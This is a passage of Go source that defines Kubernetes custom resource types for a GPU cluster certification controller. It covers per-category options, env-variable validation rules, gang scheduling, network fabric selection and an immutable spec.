	// field has no effect there.
	//
	// A certification that sets this is tuned: the variable names (not their
	// values) appear on the category's report entry, so a reader of a passing
	// result can see what the run was configured with.
	//
	// valueFrom is rejected: a variable reaches MPI ranks by value on a
	// command line, which cannot carry a reference. Use a WorkloadRun for
	// secret-sourced values. Names that Kubeflow Trainer owns (PET_* and the
	// OMPI_MCA_* launcher settings) are rejected because a user value there
	// breaks the launch rather than overriding a default.
	// +optional
	// +kubebuilder:validation:MaxItems=32
	// +kubebuilder:validation:XValidation:rule="self.all(e, !has(e.valueFrom) && !e.name.startsWith('PET_') && !(e.name in ['OMPI_MCA_orte_default_hostfile','OMPI_MCA_plm_rsh_args','OMPI_MCA_orte_keep_fqdn_hostnames','OMPI_MCA_orte_set_default_slots']))",message="env entries must not use valueFrom and must not name a variable Kubeflow Trainer owns (PET_* or the OMPI_MCA_* launcher settings)"
	Env []corev1.EnvVar `json:"env,omitempty"`
}

type CertificateCategory struct {
	// Domain is the high level Domain that the certificate belongs to like training, inference etc
	// +kubebuilder:validation:Required
	Domain string `json:"domain"`

	// Variant is the lower level type such as nemotron, deepseek, nccl etc.
	// +kubebuilder:validation:Required
	Variant string `json:"variant"`

	// options provides per-category configuration overrides.
	// Fields set here take precedence over their CertificationSpec counterparts.
	// +optional
	Options *CategoryOptions `json:"options,omitempty"`
}

// CertificationSpec defines the desired state of Certification
type CertificationSpec struct {
	// target specifies which nodes to include in the orchestration.
	// +kubebuilder:validation:Required
	Target TargetSpec `json:"target"`

	// Categories are the list of certificate categories required for the Target.
	// The MaxItems bound keeps the CEL rules nested under each category within
	// the API server's validation cost budget, which charges each such rule
	// once per possible item. The networkAttachments rules bind first, because
	// they sit under a second list. Every chart CRD must install on every
	// supported Kubernetes minor (ADR-105).
	// +kubebuilder:validation:Required
	// +kubebuilder:validation:MinItems=1
	// +kubebuilder:validation:MaxItems=64
	Categories []CertificateCategory `json:"categories,omitempty"`

	// gangScheduler opts every category's workload pods into a gang-aware
	// scheduler such as KAI Scheduler. When set, schedulerName is injected into
	// every pod template of every category's resolved TrainingRuntime and the
	// queue label is applied, so the scheduler holds all pods until the full
	// gang can be placed. Applied after catalog and platform overrides resolve,
	// so it also replaces the scheduler a catalog entry hardcodes.
	// +optional
	GangScheduler *GangSchedulerSpec `json:"gangScheduler,omitempty"`

	// fabric selects the inter-node network fabric the workloads are rendered
	// for: efa, ib, roce or tcpxo (ADR-110). It is a property of the cluster,
	// so it applies to every category and cannot be set per category.
	//
	// When set, it is validated against the target nodes before any Workflow
	// is created, and a mismatch fails the Certification with
	// FabricValidationFailed rather than rendering pods that cannot schedule:
	// efa needs vpc.amazonaws.com/efa allocatable on every target node, roce
	// on AWS needs RoCE devices from the dra.networking.k8s.aws DRA driver on
	// every target node, and the value must be one the catalog renders on the
	// detected platform and GPU architecture (AWS GB300 renders roce and efa;
	// every other target renders only its default fabric). ib and tcpxo have
	// no cluster signal and are accepted as given.
	//
	// When unset, the controller detects the fabric on AWS GB300 from those
	// same signals, and otherwise uses the platform default, which is the
	// fabric NVCRE has always rendered there. The EFA device count requested
	// per worker is read from node allocatable.
	// +optional
	Fabric Fabric `json:"fabric,omitempty"`

	// Global defaults for all categories. Per-category options override these.
	CategoryOptions `json:",inline"`
}

// CertificationStatus defines the observed state of Certification.
type CertificationStatus struct {
	// conditions represent the current state of the Certification resource.
	//
	// Condition types:
	// - "InProgress": the Certification is currently running
	// - "Succeeded": the Certification completed successfully
	// - "Failed": the Certification has failed
	//
	// The status of each condition is one of True, False, or Unknown.
	// +listType=map
	// +listMapKey=type
	// +optional
	Conditions []metav1.Condition `json:"conditions,omitempty"`

	// categoryStatuses tracks the status of each certification category.
	// +optional
	CategoryStatuses []CertificationCategoryStatus `json:"categoryStatuses,omitempty"`
}

// +kubebuilder:object:root=true
// +kubebuilder:subresource:status

// Certification is the Schema for the certifications API
type Certification struct {
	metav1.TypeMeta `json:",inline"`

	// metadata is a standard object metadata
	// +optional
	metav1.ObjectMeta `json:"metadata,omitzero"`

	// spec defines the desired state of Certification.
	// The entire spec is immutable after creation: the controller never updates
	// an active Workflow from an edited parent, so accepting edits would either
	// silently ignore them or apply them only to later categories. To run with
	// different inputs, delete the Certification and create a new one.
	// +required
	// +kubebuilder:validation:XValidation:rule="self == oldSelf",message="spec is immutable after creation"
	Spec CertificationSpec `json:"spec"`

	// status defines the observed state of Certification
	// +optional
	Status CertificationStatus `json:"status,omitzero"`
}

// +kubebuilder:object:root=true

// CertificationList contains a list of Certification
type CertificationList struct {
	metav1.TypeMeta `json:",inline"`
	metav1.ListMeta `json:"metadata,omitzero"`
	Items           []Certification `json:"items"`
}

func init() {
	Register(&Certification{}, &CertificationList{})
}
